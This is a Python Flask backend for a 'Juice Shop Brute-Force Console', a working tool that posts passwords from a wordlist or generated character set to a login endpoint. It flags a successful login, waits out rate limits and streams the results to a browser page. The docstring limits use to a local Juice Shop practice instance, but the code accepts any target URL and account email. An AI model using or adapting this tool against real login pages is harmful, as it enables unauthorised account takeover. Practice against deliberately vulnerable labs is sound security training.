"""
app.py — Local Flask backend for the Juice Shop Brute-Force Console.

Folder layout expected:
    ShowBrute/
        app.py
        engine.py
        requirements.txt
        templates/index.html

Run (from inside that folder):
    pip install -r requirements.txt
    python app.py

Then open:
    http://localhost:5000

Paste your Juice Shop login endpoint (e.g. http://localhost:3000/rest/user/login)
into the interface and hit START. All actual HTTP requests to Juice Shop are
made server-side here (no browser CORS issues), and results stream live to
the page over Server-Sent Events.

Educational use only, against your own local Juice Shop instance.
"""

import json
import queue
import threading
import time

import requests
from flask import Flask, Response, render_template, request

from engine import password_stream

app = Flask(__name__)

# --- Shared attack state -----------------------------------------------
state_lock = threading.Lock()
event_q = queue.Queue()
attack_thread = None
stop_flag = threading.Event()


def run_attack(target_url, email, mode, wordlist_lines, charset, min_len, max_len, delay):
    stop_flag.clear()
    attempts = 0
    start_time = time.time()

    try:
        stream = password_stream(mode, wordlist_lines, charset, min_len, max_len)
    except Exception as e:
        event_q.put({"type": "error", "message": f"Engine error: {e}"})
        return

    for pw in stream:
        if stop_flag.is_set():
            event_q.put({"type": "stopped", "attempts": attempts})
            return

        attempts += 1
        try:
            resp = requests.post(target_url, json={"email": email, "password": pw}, timeout=6)
        except requests.exceptions.RequestException as e:
            event_q.put({"type": "error", "message": f"Request failed: {e}"})
            return

        elapsed = time.time() - start_time
        rate = attempts / elapsed if elapsed > 0 else 0

        if resp.status_code == 200:
            event_q.put({
                "type": "success",
                "password": pw,
                "attempts": attempts,
                "elapsed": round(elapsed, 2),
            })
            return
        elif resp.status_code == 429:
            event_q.put({"type": "ratelimit", "password": pw, "attempts": attempts})
            time.sleep(max(delay, 1.0) * 3)
        else:
            event_q.put({
                "type": "attempt",
                "password": pw,
                "attempts": attempts,
                "rate": round(rate, 2),
                "elapsed": round(elapsed, 2),
            })

        if delay > 0:
            time.sleep(delay)

    event_q.put({"type": "exhausted", "attempts": attempts})


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/start", methods=["POST"])
def start():
    global attack_thread
    data = request.get_json(force=True)

    target_url = data.get("url", "").strip()
    email = data.get("email", "").strip()
    mode = data.get("mode", "wordlist")
    wordlist_text = data.get("wordlist", "")
    charset = data.get("charset", "")
    min_len = int(data.get("min_len", 1) or 1)
    max_len = int(data.get("max_len", 4) or 4)
    delay = float(data.get("delay", 0.1) or 0.1)

    if not target_url or not email:
        return {"ok": False, "error": "Target URL and email are required."}, 400

    with state_lock:
        if attack_thread and attack_thread.is_alive():
            return {"ok": False, "error": "Attack already running."}, 409

        wordlist_lines = wordlist_text.splitlines() if wordlist_text else []
        attack_thread = threading.Thread(
            target=run_attack,
            args=(target_url, email, mode, wordlist_lines, charset, min_len, max_len, delay),
            daemon=True,
        )
        attack_thread.start()

    return {"ok": True}


@app.route("/api/stop", methods=["POST"])
def stop():
    stop_flag.set()
    return {"ok": True}


@app.route("/api/stream")
def stream():
    def gen():
        while True:
            try:
                event = event_q.get(timeout=15)
                yield f"data: {json.dumps(event)}\n\n"
            except queue.Empty:
                yield ": keepalive\n\n"

    return Response(gen(), mimetype="text/event-stream")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False, threaded=True)
